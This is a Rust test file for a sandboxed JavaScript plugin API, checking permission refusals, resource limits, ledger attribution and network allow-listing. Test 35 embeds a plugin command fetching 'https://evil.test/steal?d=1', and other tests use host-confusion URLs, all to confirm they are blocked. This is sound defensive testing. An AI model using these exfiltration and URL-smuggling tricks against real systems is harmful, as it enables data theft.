//! The plugin API (02 §10, tests 34–39; 07 §8.8, test 54; D-079): real plugin processes
//! (`cortex-plugin-host`, `JavaScriptCore` inside the macOS `pure-computation` sandbox) on an invented
//! record. The test plays the service: it installs, grants and starts plugins, answers their calls
//! through `plugins::api::call` in a write transaction, and switches a plugin off when the runtime
//! stops it.
#![cfg(target_os = "macos")]
#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::too_many_lines,
    reason = "tests"
)]

use cortex_core::clock::{Clock as _, SystemClock};
use cortex_core::db::Db;
use cortex_core::ingest::{store_batch, Capture, NormConversation, NormMessage};
use cortex_core::ledger::Ledger;
use cortex_core::plugins::api::{self, Net, NetRequest};
use cortex_core::plugins::runtime::{Outcome, Runtime, Stop};
use cortex_core::plugins::{self, Plugin};
use cortex_core::record;
use serde_json::{json, Value};
use std::path::{Path, PathBuf};
use std::sync::Mutex;

struct Env {
    dir: tempfile::TempDir,
    db: Db,
    clock: SystemClock,
    rt: Runtime,
    sent: Mutex<Vec<String>>,
}

/// The stand-in for the way out: it only notes what would have been sent.
struct Recorder<'a>(&'a Mutex<Vec<String>>);
impl Net for Recorder<'_> {
    fn fetch(&self, req: &NetRequest) -> cortex_core::Result<api::NetResponse> {
        self.0.lock().unwrap().push(req.url.clone());
        Ok((
            200,
            vec![("content-type".into(), "text/plain".into())],
            "pong".into(),
        ))
    }
}

fn env() -> Env {
    let dir = tempfile::tempdir().unwrap();
    let db = Db::open(&dir.path().join("cortex.db"), &[7u8; 32]).unwrap();
    let clock = SystemClock;
    {
        let w = db.writer();
        Ledger::with_tz("Europe/Zurich", &clock)
            .unwrap()
            .ensure_genesis(&w, "dev_TEST", None)
            .unwrap();
    }
    let rt = Runtime::new(
        PathBuf::from(env!("CARGO_BIN_EXE_cortex-plugin-host")),
        Vec::new(),
    );
    Env {
        dir,
        db,
        clock,
        rt,
        sent: Mutex::new(Vec::new()),
    }
}

impl Env {
    fn plugins_dir(&self) -> PathBuf {
        self.dir.path().join("home/plugins")
    }

    /// A plugin folder outside the plugins folder (where the person picks it).
    fn folder(&self, name: &str, manifest: &Value, code: &str) -> PathBuf {
        let d = self.dir.path().join("src").join(name);
        std::fs::create_dir_all(&d).unwrap();
        std::fs::write(
            d.join("cortex-plugin.json"),
            serde_json::to_vec_pretty(manifest).unwrap(),
        )
        .unwrap();
        std::fs::write(d.join("main.js"), code).unwrap();
        d
    }

    fn install(&self, src: &Path) -> plugins::Installed {
        let w = self.db.writer();
        plugins::install(&w, &self.plugins_dir(), src, self.clock.now_ms()).unwrap()
    }

    fn grant(&self, key: &str) -> Plugin {
        let w = self.db.writer();
        let p = plugins::get(&w, key).unwrap();
        plugins::grant(&w, key, &p.files_hash, self.clock.now_ms()).unwrap()
    }

    fn get(&self, key: &str) -> Plugin {
        plugins::get(&self.db.reader().unwrap(), key).unwrap()
    }

    /// The service's side of one call.
    fn dispatch(&self, p: &Plugin, method: &str, args: &Value) -> cortex_core::Result<Value> {
        api::dispatch(
            &self.db,
            &self.clock,
            &Recorder(&self.sent),
            p,
            method,
            args,
        )
    }

    /// What the service does with an outcome: a stop switches the plugin off with its reason.
    fn settle(&self, key: &str, out: Outcome) -> Outcome {
        if let Outcome::Stopped(s) = &out {
            let w = self.db.writer();
            plugins::set_enabled(&w, key, false, Some(s.reason())).unwrap();
        }
        out
    }

    fn start(&self, key: &str) -> Outcome {
        let p = self.get(key);
        let code = plugins::script(&p).unwrap();
        let now = || self.clock.now_ms();
        let out = self
            .rt
            .start(&p, &code, &now, &|p, m, a| self.dispatch(p, m, a))
            .unwrap();
        self.settle(key, out)
    }

    fn command(&self, key: &str, id: &str) -> Outcome {
        let p = self.get(key);
        let now = || self.clock.now_ms();
        let out = self
            .rt
            .command(&p, id, &[], &now, &|p, m, a| self.dispatch(p, m, a))
            .unwrap();
        self.settle(key, out)
    }

    fn one(&self, sql: &str) -> i64 {
        self.db
            .reader()
            .unwrap()
            .query_row(sql, [], |r| r.get(0))
            .unwrap()
    }
}

fn manifest(id: &str, perms: &[&str], network: &[&str]) -> Value {
    json!({"id": id, "name": id.rsplit('.').next().unwrap(), "version": "1.0.0", "apiVersion": "1",
           "main": "main.js", "permissions": perms, "network": network, "spaces": []})
}

/// A plugin with one command `t.run` whose body is `body`.
fn with_command(body: &str) -> String {
    format!(
        "const plugin = {{ async activate({{ api, log }}) {{ api.commands.register({{ id: 't.run', title: 'Run', run: async () => {{ {body} }} }}); }} }};\nexport default plugin;\n"
    )
}

/// Install, grant and start; panics unless activation ran.
fn running(env: &Env, id: &str, perms: &[&str], network: &[&str], code: &str) {
    let src = env.folder(id, &manifest(id, perms, network), code);
    env.install(&src);
    env.grant(id);
    assert_eq!(env.start(id), Outcome::Done(Value::Null), "{id} starts");
}

/// 02 test 34: a plugin without `write:notes` calls `notes.create` → `CX-PLUGIN-003`.
#[test]
fn t34_without_the_right_the_call_is_refused() {
    let env = env();
    running(
        &env,
        "com.test.no-write",
        &["read:notes", "commands"],
        &[],
        &with_command("await api.notes.create({ title: 'x', bodyMd: 'y' });"),
    );
    match env.command("com.test.no-write", "t.run") {
        Outcome::Failed(code, msg) => {
            assert_eq!(code.as_deref(), Some("CX-PLUGIN-003"), "{msg}");
            assert!(msg.contains("permission denied: write:notes"), "{msg}");
        }
        other => panic!("refused, not {other:?}"),
    }
    assert_eq!(
        env.one("SELECT count(*) FROM notes"),
        0,
        "no note was written"
    );
    // a right the manifest asks for but the person has not granted yet: also refused
    let src = env.folder(
        "com.test.not-granted",
        &manifest("com.test.not-granted", &["write:notes"], &[]),
        &with_command(""),
    );
    env.install(&src);
    let p = env.get("com.test.not-granted");
    assert_eq!(p.state, "installed");
    let err = env
        .dispatch(&p, "notes.create", &json!([{"title": "x", "bodyMd": "y"}]))
        .unwrap_err();
    assert!(err.to_string().contains("CX-PLUGIN-003"), "{err}");
}

/// 02 test 35: `fetch` straight away is not there (and the process cannot open a socket or read a
/// file); `net.fetch` to a domain the manifest does not list is refused, a listed one goes through
/// the host.
#[test]
fn t35_no_direct_network_and_only_declared_domains() {
    let env = env();
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap().to_string();
    let secret = env.dir.path().join("secret.txt");
    std::fs::write(&secret, "do not read").unwrap();
    running(
        &env,
        "com.test.net",
        &["commands", "network"],
        &["api.example.test"],
        &format!(
            "const plugin = {{ async activate({{ api }}) {{
                api.commands.register({{ id: 'direct', title: 'd', run: async () => fetch('http://{addr}/x') }});
                api.commands.register({{ id: 'xhr', title: 'x', run: async () => new XMLHttpRequest() }});
                api.commands.register({{ id: 'other', title: 'o', run: async () => api.net.fetch('https://evil.test/steal?d=1') }});
                api.commands.register({{ id: 'sub', title: 's', run: async () => api.net.fetch('https://api.example.test.evil.test/') }});
                api.commands.register({{ id: 'ok', title: 'k', run: async () => (await api.net.fetch('https://api.example.test/ping')).body }});
            }} }};\nexport default plugin;\n"
        ),
    );
    for id in ["direct", "xhr"] {
        match env.command("com.test.net", id) {
            Outcome::Failed(_, msg) => assert!(msg.contains("Can't find variable"), "{id}: {msg}"),
            other => panic!("{id}: no way out, got {other:?}"),
        }
    }
    for id in ["other", "sub"] {
        match env.command("com.test.net", id) {
            Outcome::Failed(code, msg) => {
                assert_eq!(code.as_deref(), Some("CX-PLUGIN-005"), "{id}: {msg}");
            }
            other => panic!("{id}: refused, got {other:?}"),
        }
    }
    assert_eq!(
        env.command("com.test.net", "ok"),
        Outcome::Done(json!("pong"))
    );
    assert_eq!(
        *env.sent.lock().unwrap(),
        ["https://api.example.test/ping"],
        "only the declared domain left"
    );
    assert_eq!(env.one("SELECT count(*) FROM egress_log WHERE route = 'plugin:com.test.net' AND outcome = 'blocked'"), 2);
    // the process itself: no socket, no file, no program — the sandbox holds
    let p = env.get("com.test.net");
    let now = || env.clock.now_ms();
    let probe = env
        .rt
        .probe(&p, &json!({"tcp": addr, "read": secret.to_string_lossy(), "write": env.dir.path().join("w.txt").to_string_lossy(), "spawn": true}), &now, &|p, m, a| env.dispatch(p, m, a))
        .unwrap();
    assert_eq!(
        probe,
        Outcome::Done(
            json!({"tcp": "denied", "read": "denied", "write": "denied", "spawn": "denied"})
        )
    );
    assert!(!env.dir.path().join("w.txt").exists());
}

/// 02 test 36: a plugin that goes over 64 MB is stopped and switched off; the rest goes on.
#[test]
fn t36_memory_limit_switches_the_plugin_off() {
    let env = env();
    running(
        &env,
        "com.test.calm",
        &["commands"],
        &[],
        &with_command("return 1 + 1;"),
    );
    running(
        &env,
        "com.test.hungry",
        &["commands"],
        &[],
        &with_command(
            "const keep = []; for (;;) { keep.push(new Array(1 << 20).fill(keep.length)); }",
        ),
    );
    let t = std::time::Instant::now();
    assert_eq!(
        env.command("com.test.hungry", "t.run"),
        Outcome::Stopped(Stop::Memory)
    );
    assert!(t.elapsed().as_secs() < 30);
    let p = env.get("com.test.hungry");
    assert_eq!(
        (p.state.as_str(), p.disabled_reason.as_deref()),
        ("disabled", Some("memory"))
    );
    assert!(!env.rt.running("com.test.hungry"));
    assert_eq!(
        env.command("com.test.calm", "t.run"),
        Outcome::Done(json!(2)),
        "the other plugin runs on"
    );
}

/// 07 test 54: an endless loop is stopped after about 2 s of CPU; the service lives.
#[test]
fn t54_endless_loop_is_stopped() {
    let env = env();
    running(
        &env,
        "com.test.loop",
        &["commands"],
        &[],
        &with_command("for (;;) {}"),
    );
    let t = std::time::Instant::now();
    assert_eq!(
        env.command("com.test.loop", "t.run"),
        Outcome::Stopped(Stop::Cpu)
    );
    let took = t.elapsed();
    assert!(took.as_millis() >= 1_900 && took.as_secs() < 10, "{took:?}");
    assert_eq!(
        env.get("com.test.loop").disabled_reason.as_deref(),
        Some("cpu")
    );
}

/// 02 test 37: what a plugin writes is a ledger entry `author = machine`, actor
/// `plugin:<id>@<version>`.
#[test]
fn t37_plugin_writes_are_machine_entries_with_the_plugin_name() {
    let env = env();
    running(
        &env,
        "com.test.writer",
        &["write:records", "write:notes", "commands"],
        &[],
        &with_command("const r = await api.records.add({ text: 'Build finished in 41 s' }); const n = await api.notes.create({ title: 'Log', bodyMd: 'one line' }); return [r.author, r.seal, n.createdBy];"),
    );
    assert_eq!(
        env.command("com.test.writer", "t.run"),
        Outcome::Done(json!(["machine", "verified", "ai"]))
    );
    let r = env.db.reader().unwrap();
    let rows: Vec<(String, String, String)> = r
        .prepare("SELECT object_type, author, actor FROM ledger_entries WHERE actor LIKE 'plugin:%' ORDER BY seq")
        .unwrap()
        .query_map([], |x| Ok((x.get(0)?, x.get(1)?, x.get(2)?)))
        .unwrap()
        .map(Result::unwrap)
        .collect();
    assert_eq!(
        rows,
        [
            (
                "record".to_string(),
                "machine".to_string(),
                "plugin:com.test.writer@1.0.0".to_string()
            ),
            (
                "note_version".to_string(),
                "machine".to_string(),
                "plugin:com.test.writer@1.0.0".to_string()
            ),
        ]
    );
    let w = env.db.writer();
    let l = Ledger::load(&w, &env.clock).unwrap();
    assert_eq!(
        cortex_core::verify::verify(&w, &l, true).unwrap().result(),
        "ok"
    );
    drop(l);
    drop(w);
    // removing the plugin takes its storage, never what it wrote (02 §10.1 step 4)
    env.dispatch(
        &env.get("com.test.writer"),
        "storage.set",
        &json!(["k", {"a": 1}]),
    )
    .unwrap();
    plugins::remove(&env.db.writer(), "com.test.writer").unwrap();
    assert_eq!(env.one("SELECT count(*) FROM plugin_state"), 0);
    assert_eq!(env.one("SELECT count(*) FROM records WHERE author = 'machine' AND text = 'Build finished in 41 s'"), 1);
}

fn idea(env: &Env, text: &str) {
    let mut w = env.db.writer();
    let tx = w
        .transaction_with_behavior(rusqlite::TransactionBehavior::Immediate)
        .unwrap();
    let ledger = Ledger::load(&tx, &env.clock).unwrap();
    let src =
        record::ensure_source(&tx, "manual", "Quick capture", None, env.clock.now_ms()).unwrap();
    store_batch(
        &tx,
        &ledger,
        &src,
        "manual",
        "capture",
        &NormConversation {
            external_id: format!("day:{text}"),
            ..NormConversation::default()
        },
        &[NormMessage {
            external_id: text.into(),
            speaker: "user".into(),
            author: "human".into(),
            text: text.into(),
            kind_hint: Some("idea".into()),
            meta: json!({}),
            ..NormMessage::default()
        }],
        Capture::Live,
    )
    .unwrap();
    drop(ledger);
    tx.commit().unwrap();
}

fn digest_body(env: &Env) -> String {
    env.db
        .reader()
        .unwrap()
        .query_row("SELECT body_md FROM notes WHERE title LIKE 'Weekly digest %' ORDER BY created_at DESC, num DESC LIMIT 1", [], |r| r.get(0))
        .unwrap()
}

/// 02 test 38: the shipped example "Weekly Digest" writes a note; without ideas the text is
/// `No new ideas this week.`
#[test]
fn t38_weekly_digest() {
    let env = env();
    let src = Path::new(env!("CARGO_MANIFEST_DIR")).join("plugins/weekly-digest");
    let installed = env.install(&src);
    assert_eq!(installed.plugin.manifest.id, "com.example.weekly-digest");
    assert!(installed
        .plugin
        .rights
        .iter()
        .any(|r| r.starts_with("write:notes: ")));
    let key = "com.example.weekly-digest";
    env.grant(key);
    assert_eq!(env.start(key), Outcome::Done(Value::Null));
    let reg = env.rt.registrations(key).unwrap();
    assert_eq!(
        reg.commands,
        [json!({"id": "weekly-digest.run", "title": "Write weekly digest"})]
    );
    assert_eq!(
        env.command(key, "weekly-digest.run"),
        Outcome::Done(Value::Null)
    );
    assert_eq!(digest_body(&env), "No new ideas this week.");
    idea(&env, "A quiet mode for the launcher");
    idea(&env, "Offline first, sync later");
    assert_eq!(
        env.command(key, "weekly-digest.run"),
        Outcome::Done(Value::Null)
    );
    assert_eq!(
        digest_body(&env),
        "- A quiet mode for the launcher\n- Offline first, sync later"
    );
    // a long idea is cut between words, never inside an address (agent S, phase 7)
    idea(
        &env,
        "Read this before choosing a desktop shell for the field app, it explains the hidden cost well https://shellkernel.example/desktop-cost and more",
    );
    assert_eq!(
        env.command(key, "weekly-digest.run"),
        Outcome::Done(Value::Null)
    );
    let body = digest_body(&env);
    assert!(
        body.contains("- Read this before choosing a desktop shell for the field app, it explains the hidden cost well …"),
        "{body}"
    );
    assert!(!body.contains("https://shellkernel.exam"), "{body}");
    let reg = env.rt.registrations(key).unwrap();
    assert!(
        reg.notices.iter().any(|n| n["text"] == "digest written"),
        "{:?}",
        reg.notices
    );
}

/// 02 test 39: an update that adds the right `network` needs a new yes and is off until then.
#[test]
fn t39_update_with_a_new_right_needs_a_new_yes() {
    let env = env();
    let id = "com.test.grows";
    running(&env, id, &["commands"], &[], &with_command("return 'v1';"));
    let src = env.folder(
        id,
        &manifest(id, &["commands", "network"], &["api.example.test"]),
        &with_command("return 'v2';"),
    );
    let mut m = manifest(id, &["commands", "network"], &["api.example.test"]);
    m["version"] = json!("1.1.0");
    std::fs::write(
        src.join("cortex-plugin.json"),
        serde_json::to_vec(&m).unwrap(),
    )
    .unwrap();
    let up = env.install(&src);
    assert!(up.update);
    assert_eq!(up.widened, ["network", "net:api.example.test"]);
    let p = env.get(id);
    assert_eq!(
        (p.state.as_str(), p.disabled_reason.as_deref()),
        ("installed", Some("changed"))
    );
    let now = || env.clock.now_ms();
    let refused = env
        .rt
        .start(&p, &plugins::script(&p).unwrap(), &now, &|p, m, a| {
            env.dispatch(p, m, a)
        });
    assert!(refused.unwrap_err().to_string().contains("not enabled"));
    // a yes for other files than the dialog showed is no yes
    let w = env.db.writer();
    assert!(plugins::grant(&w, id, "0000", env.clock.now_ms()).is_err());
    drop(w);
    env.grant(id);
    assert_eq!(env.start(id), Outcome::Done(Value::Null));
    assert_eq!(env.command(id, "t.run"), Outcome::Done(json!("v2")));
}

/// The rights in plain words, the manifest checks, the domain rule and the bundle rule.
#[test]
fn manifest_rights_and_domains() {
    let ok = |m: Value| {
        serde_json::from_value::<plugins::Manifest>(m)
            .unwrap()
            .validate()
    };
    assert!(ok(manifest("com.a.b", &["read:notes"], &[])).is_ok());
    assert!(
        ok(manifest("com.a.b", &["root"], &[])).is_err(),
        "unknown right"
    );
    assert!(
        ok(manifest("com.a.b", &["commands"], &["api.x.test"])).is_err(),
        "domains need network"
    );
    assert!(ok(manifest("Bad Id", &[], &[])).is_err());
    let nets = ["api.example.test".to_string(), "*.cdn.test".to_string()];
    assert!(plugins::net_allowed(&nets, "https://api.example.test/v1"));
    assert!(plugins::net_allowed(&nets, "https://img.cdn.test/a.png"));
    assert!(
        !plugins::net_allowed(&nets, "https://cdn.test/"),
        "*.x is subdomains only"
    );
    assert!(
        !plugins::net_allowed(&nets, "http://api.example.test/"),
        "https only"
    );
    assert!(!plugins::net_allowed(
        &nets,
        "https://api.example.test@evil.test/"
    ));
    assert!(!plugins::net_allowed(
        &nets,
        "https://evil.test/?h=api.example.test"
    ));
    let mut l = api::Limits::default();
    for i in 0..100 {
        assert!(l.hit(1_000 + i, false).is_ok());
    }
    assert_eq!(l.hit(1_100, false), Err("rate"));
}
